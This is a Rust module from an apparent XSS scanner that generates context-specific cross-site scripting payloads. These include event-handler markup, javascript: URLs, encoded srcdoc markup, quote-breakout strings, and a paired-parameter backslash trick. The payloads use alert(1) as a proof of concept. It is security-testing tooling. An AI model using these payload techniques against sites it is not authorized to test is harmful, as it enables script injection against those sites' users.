//! Payloads for the exact place a value came back in, sent before the catalog.
//!
//! The catalog answers a context (`'…'` in a script) and the characters that come
//! through. These need more than that. For a script string whose quote does not
//! come through: where the script is, or what else is on the line. For a value
//! that the page checks: what the check wants to see beside the payload.

use super::*;
use crate::scanning::markers;
use crate::utils::html::segments::{Segment, SegmentKind, segments};

/// Most copies of the value looked at in one page.
const MAX_COPIES: usize = 64;

/// Most payloads for the handlers of one page.
const MAX_IN_HANDLERS: usize = 4;

/// The quote of the script string the value is in.
fn script_quote(param: &Param) -> Option<char> {
    match param.injection_context {
        Some(InjectionContext::Javascript(Some(DelimiterType::SingleQuote))) => Some('\''),
        Some(InjectionContext::Javascript(Some(DelimiterType::DoubleQuote))) => Some('"'),
        _ => None,
    }
}

/// Whether each of `chars` comes through. A page that refuses a value for one
/// character was asked for each on its own.
fn is_raw(param: &Param, chars: &str) -> bool {
    let known = match &param.filter {
        Some(filter) => Some(&filter.allowed),
        None => param.valid_specials.as_ref(),
    };
    known.is_some_and(|known| chars.chars().all(|c| known.contains(&c)))
}

/// [`script_quote`], if it does not come through.
fn shut_in(param: &Param) -> Option<char> {
    let known = param.filter.is_some() || param.valid_specials.is_some();
    script_quote(param).filter(|quote| known && !is_raw(param, quote.encode_utf8(&mut [0; 4])))
}

/// The call to make with the characters that come through.
fn call(param: &Param) -> Option<&'static str> {
    if is_raw(param, "()") {
        Some("alert(1)")
    } else {
        is_raw(param, "`").then_some("alert`1`")
    }
}

/// What leads from the end of the string to a new statement.
fn statement_after_string(param: &Param, quote: char) -> String {
    let closer = param.js_breakout.as_deref().unwrap_or_default();
    format!("{};", closer.strip_prefix(quote).unwrap_or(closer))
}

/// An element and its attributes for a value that names one (`<{{tag}} class="…">`).
/// Escaped markup needs no more than white space there, or a `/`. The last one is for
/// a name that starts before the value.
fn element_payloads(param: &Param) -> Vec<String> {
    let call = match call(param) {
        Some(call) if !param.case_folded => call,
        _ => crate::payload::synthesis::REFERENCE_CALL,
    };
    [
        format!("img src=x onerror={call} class={{CLASS}} x="),
        format!("svg/onload={call}//"),
        format!("svg onload={call} class={{CLASS}} x="),
        format!("x onfocus={call} autofocus tabindex=0 class={{CLASS}} x="),
        // Without the name of a dialog, and without a handler.
        "img src=x onerror=self[`al`+`ert`](1) class={CLASS} x=".to_string(),
        "iframe src=javascript:alert(1) class={CLASS} x=".to_string(),
    ]
    .map(|payload| markers::fill_markers(&payload))
    .to_vec()
}

/// Markup for a value in a `srcdoc`, which the browser decodes before it parses it:
/// a filter that takes or refuses a raw `<` may not know the reference.
fn srcdoc_payloads(param: &Param, page: &str) -> Vec<String> {
    let is_known =
        |filter: &FilterFingerprint| filter.allowed.contains(&'<') || filter.encoded.contains(&'<');
    let in_srcdoc = |segment: &crate::utils::html::segments::Segment| {
        let is_srcdoc = matches!(&segment.kind, SegmentKind::AttrValue { name, .. }
            if name.eq_ignore_ascii_case("srcdoc"));
        let value = &page[segment.start..segment.end];
        is_srcdoc && find_ascii_ci(value, markers::open_marker()).is_some()
    };
    if param.filter.as_ref().is_some_and(is_known) || !segments(page).any(|s| in_srcdoc(&s)) {
        return Vec::new();
    }
    [
        "&lt;svg onload=alert(1) class={CLASS}&gt;",
        "&lt;svg/onload=alert(1)&gt;",
        "&lt;iframe/src=javascript:alert(1)&gt;",
    ]
    .map(markers::fill_markers)
    .to_vec()
}

/// What a page calls to make elements of a string.
const MARKUP_SINKS: &[&str] = &[
    "innerHTML",
    "outerHTML",
    "insertAdjacentHTML",
    "document.write",
    "createContextualFragment",
    "srcdoc",
    ".html(",
    ".append(",
    ".prepend(",
    ".before(",
    ".after(",
];

/// An element for a script string that the value cannot leave, as the server escapes it,
/// but that a script of the page may write as markup: `"\u003cimg …\u003e"` is one again
/// by then.
fn written_string_payload(param: &Param, page: &str) -> Option<String> {
    let scripts = segments(page).filter(|segment| {
        matches!(&segment.kind, SegmentKind::RawText { element, .. }
            if element.eq_ignore_ascii_case("script"))
    });
    let mut value = None;
    let mut has_sink = false;
    for script in scripts {
        let text = &page[script.start..script.end];
        has_sink |= MARKUP_SINKS.iter().any(|sink| text.contains(sink));
        let mut copies = text.split(markers::open_marker()).skip(1);
        value = value.or_else(|| {
            copies.find_map(|copy| {
                let source = copy.split_once(markers::close_marker())?.0;
                let is_shut_in = !source.contains('<') || source.contains("\\/");
                let value = crate::scanning::js_context_verify::js_string_value(source)?;
                (is_shut_in && ['<', '>', '='].iter().all(|c| value.contains(*c))).then_some(value)
            })
        });
    }
    let value = value.filter(|_| has_sink)?;
    let call = if param.case_folded {
        crate::payload::synthesis::REFERENCE_CALL
    } else if value.contains('(') && value.contains(')') {
        "alert(1)"
    } else if value.contains('`') {
        "alert`1`"
    } else {
        crate::payload::synthesis::REFERENCE_CALL
    };
    let payload = format!("<img src=x onerror={call} class={{CLASS}}>");
    Some(markers::fill_markers(&payload))
}

/// The payloads for `param`, whose active probe `page` answers. A page that
/// refused the probe shows nothing of it, but `place` may, the page of a value that
/// it does not refuse.
pub(super) fn payloads(param: &Param, page: &str, place: &str) -> Vec<String> {
    let mut payloads = payloads_in_place(param, page, place);
    let written = written_string_payload(param, page);
    payloads.splice(
        0..0,
        written.filter(|_| param.pre_encoding_pipeline.is_none()),
    );
    payloads
}

fn payloads_in_place(param: &Param, page: &str, place: &str) -> Vec<String> {
    use crate::encoding::pipeline::EncodingStep;
    // A value that the page checks, with what has to stay in front of it.
    let steps = param.pre_encoding_pipeline.iter().flat_map(|p| &p.steps);
    let mut kept = steps.filter_map(|step| match step {
        EncodingStep::Splice { prefix, .. } => Some(&**prefix),
        _ => None,
    });
    if let Some(prefix) = kept.next() {
        return match &param.injection_context {
            // Such a check often refuses white space.
            Some(InjectionContext::Html(None)) => vec!["<svg/onload=alert(1)>".to_string()],
            Some(InjectionContext::AttributeUrl(_)) => {
                let scheme = match prefix {
                    "" => "javascript:",
                    script if script.starts_with("javascript:") => "",
                    _ => return Vec::new(),
                };
                ["alert(1)", "alert`1`"]
                    .map(|call| format!("{scheme}{call}//"))
                    .to_vec()
            }
            _ => Vec::new(),
        };
    }
    if copies::names_element(place) {
        return element_payloads(param);
    }
    let in_srcdoc = srcdoc_payloads(param, place);
    if !in_srcdoc.is_empty() {
        return in_srcdoc;
    }
    let Some(call) = call(param) else {
        return Vec::new();
    };
    // The context may be that of another copy than the one in a handler.
    let quote = script_quote(param).unwrap_or('\'');
    // The browser decodes the reference in an attribute, and the percent escape in
    // a `javascript:` URL.
    let encoded_as = |quote: char| {
        match quote {
            '\'' => ["&#39;", "%27"],
            _ => ["&#34;", "%22"],
        }
        .map(|quote| format!("{quote}-{call}-{quote}"))
    };
    let encoded = encoded_as(quote);
    let (open, close) = (markers::open_marker(), markers::close_marker());
    if !page.contains(open) {
        return match shut_in(param) {
            Some(_) => encoded.to_vec(),
            None => Vec::new(),
        };
    }
    let mut payloads: Vec<String> = Vec::new();
    let holds_value = |segment: &Segment| page[segment.start..segment.end].contains(open);
    for segment in segments(page).filter(holds_value).take(MAX_COPIES) {
        let text = &page[segment.start..segment.end];
        let Some(at) = text.find(open) else {
            continue;
        };
        match &segment.kind {
            SegmentKind::AttrValue { name, .. } => {
                let decode = crate::scanning::check_reflection::decode_html_entities;
                if !mining::attribute_holds_script(name, &decode(&text[..at])) {
                    continue;
                }
                let value = &text[at + open.len()..];
                let value = decode(value.split(close).next().unwrap_or_default());
                let code = decode(&text[..at]);
                // Each of them may have a quote of its own.
                let quote = match mining::open_quote(&code) {
                    Some(DelimiterType::SingleQuote) => '\'',
                    Some(DelimiterType::DoubleQuote) => '"',
                    _ => quote,
                };
                if is_escaped_alone(&value, quote) {
                    let end = crate::payload::js_breakout::compute_js_breakout(&code);
                    // The call runs before a function that the page may not have.
                    let behind = end.strip_prefix(quote).unwrap_or(&end);
                    payloads.push(format!("\\{quote}-{call}{behind}//"));
                }
                if copies::closes_js_string(&value, quote) {
                    continue;
                }
                let ways = if mining::is_event_handler_attribute(name) {
                    1
                } else {
                    2
                };
                for payload in &encoded_as(quote)[..ways] {
                    if !payloads.contains(payload) {
                        payloads.push(payload.clone());
                    }
                }
            }
            SegmentKind::RawText { element, .. }
                if element.eq_ignore_ascii_case("script")
                    && shut_in(param).is_some()
                    && is_raw(param, "\\/;")
                    && repeats_on_line(text, at, quote, open, close) =>
            {
                let end = statement_after_string(param, quote);
                return vec![format!("{end}{call}//\\")];
            }
            _ => {}
        }
    }
    payloads.truncate(MAX_IN_HANDLERS);
    payloads
}

/// Whether the server seems to put a `\` before the `quote` of the probe and to leave the `\`
/// of it as it is: `\'` ends the string then. The probe has its `\` in front of its `'`, so
/// one that escapes the `\` alone may look the same.
fn is_escaped_alone(value: &str, quote: char) -> bool {
    let slashes = |quote: char| {
        let before = value.split(quote).next().unwrap_or_default();
        before.len() - before.trim_end_matches('\\').len()
    };
    let is_there = value.contains(quote);
    is_there
        && match quote {
            '\'' => slashes('\'') == 2,
            _ => slashes(quote) == 1 && slashes('\'') <= 2,
        }
}

/// Whether the value that starts at `at` is the last thing in its string, and is
/// in another string on the same line. A `\` at its end takes the quote then, so
/// the second copy is code: `a='…\', b='…\'`.
fn repeats_on_line(script: &str, at: usize, quote: char, open: &str, close: &str) -> bool {
    let line = script[at..].lines().next().unwrap_or_default();
    let mut copies = line.split(open).skip(1).take(MAX_COPIES);
    let Some((value, between)) = copies.next().and_then(|copy| copy.split_once(close)) else {
        return false;
    };
    // An escaped backslash takes nothing.
    !value.contains("\\\\")
        && between.starts_with(quote)
        && between.matches(quote).count() == 2
        && between.ends_with(quote)
        && copies.next().is_some()
}

/// `param`, sent with `query` for the other parameters.
pub(crate) fn with_query(param: &Param, target: &Target, query: &str) -> Param {
    Param {
        form_action_url: Some(target.url.to_string()),
        form_fields: Some(query.into()),
        ..param.clone()
    }
}

/// Two parameters in neighbouring strings of one line: a `\` in the first takes
/// its quote, and the second is code ([`Param::paired_payload`]). One request for
/// the whole target, if two parameters qualify.
pub(super) async fn pair_script_strings(target: &Target, params: &mut [Param]) {
    use crate::scanning::url_inject::effective_query_base;
    // A form's token would have to be renewed for it.
    if target.data.is_some() {
        return;
    }
    let mut asked: Vec<usize> = (0..params.len())
        .filter(|&i| {
            let p = &params[i];
            p.location == Location::Query
                && effective_query_base(&target.url, p).path() == target.url.path()
                && p.wire_name.is_none()
                && p.pre_encoding.is_none()
                && p.pre_encoding_pipeline.is_none()
                // Markup for a sink is no way out of the string.
                && p.observed_payloads.iter().all(|p| p.contains('<'))
                && shut_in(p).is_some()
                && call(p).is_some()
                && is_raw(p, "\\/;")
                // An end tag of the script does it alone.
                && !is_raw(p, "<>")
        })
        .collect();
    asked.truncate(MAX_COPIES);
    if asked.len() < 2 {
        return;
    }
    let open = markers::open_marker();
    // With what the form on the page adds, if they came from there.
    let page = effective_query_base(&target.url, &params[asked[0]]);
    let with = |values: &dyn Fn(&str) -> Option<String>| {
        let mut url = page.clone();
        let mut pairs: Vec<(String, String)> = url.query_pairs().into_owned().collect();
        for (name, value) in &mut pairs {
            if let Some(new) = values(name) {
                *value = new;
            }
        }
        for &i in &asked {
            let name = &params[i].name;
            if !pairs.iter().any(|(n, _)| n == name)
                && let Some(new) = values(name)
            {
                pairs.push((name.clone(), new));
            }
        }
        url.query_pairs_mut().clear().extend_pairs(&pairs);
        url
    };
    let number = |name: &str| asked.iter().position(|&i| params[i].name == name);
    let url = with(&|name| number(name).map(|n| format!("{open}{n}_\\")));
    let first = Param::new(params[asked[0]].name.clone(), "", Location::Query);
    let probe = with_query(&first, target, url.query().unwrap_or_default());
    let client = target.build_client_or_default();
    let answer = send_probe_request_detailed(&client, target, &probe, &format!("{open}0_\\")).await;
    let Some(page) = answer.text.filter(|_| answer.actionable) else {
        return;
    };
    let mut pairs: Vec<(usize, usize)> = Vec::new();
    for segment in segments(&page) {
        let SegmentKind::RawText { element, .. } = &segment.kind else {
            continue;
        };
        if !element.eq_ignore_ascii_case("script") {
            continue;
        }
        for line in page[segment.start..segment.end].lines() {
            // `(parameter, what follows its value)` of each copy.
            let copies: Vec<(usize, &str)> = line
                .split(open)
                .skip(1)
                .take(MAX_COPIES)
                .filter_map(|copy| {
                    let (n, rest) = copy.split_once("_\\")?;
                    Some((*asked.get(n.parse::<usize>().ok()?)?, rest))
                })
                .collect();
            for next in copies.windows(2) {
                let ((first, between), (second, _)) = (next[0], next[1]);
                let Some(quote) = shut_in(&params[first]) else {
                    continue;
                };
                if first != second
                    && shut_in(&params[second]) == Some(quote)
                    && between.starts_with(quote)
                    && between.ends_with(quote)
                    && between.matches(quote).count() == 2
                    && pairs.iter().all(|&(_, taken)| taken != second)
                {
                    pairs.push((first, second));
                }
            }
        }
    }
    let ready: Vec<(usize, String, String)> = pairs
        .into_iter()
        .filter_map(|(first, second)| {
            let (taker, name) = (&params[first], &params[first].name);
            let quote = shut_in(taker)?;
            // What the page takes for a value, not a lone `\`.
            let value = format!("{}\\", taker.value.trim_end_matches('\\'));
            let url = with(&|n| (n == name).then(|| value.clone()));
            let code = format!(
                "{}{}//",
                statement_after_string(taker, quote),
                call(&params[second])?
            );
            Some((second, url.query()?.to_string(), code))
        })
        .collect();
    for (second, query, code) in ready {
        let param = &mut params[second];
        crate::dbg_log!(
            "param {}: runs once a `\\` ends the string before it",
            param.name
        );
        param.paired_payload = Some((query, code));
    }
}

#[cfg(test)]
mod tests;
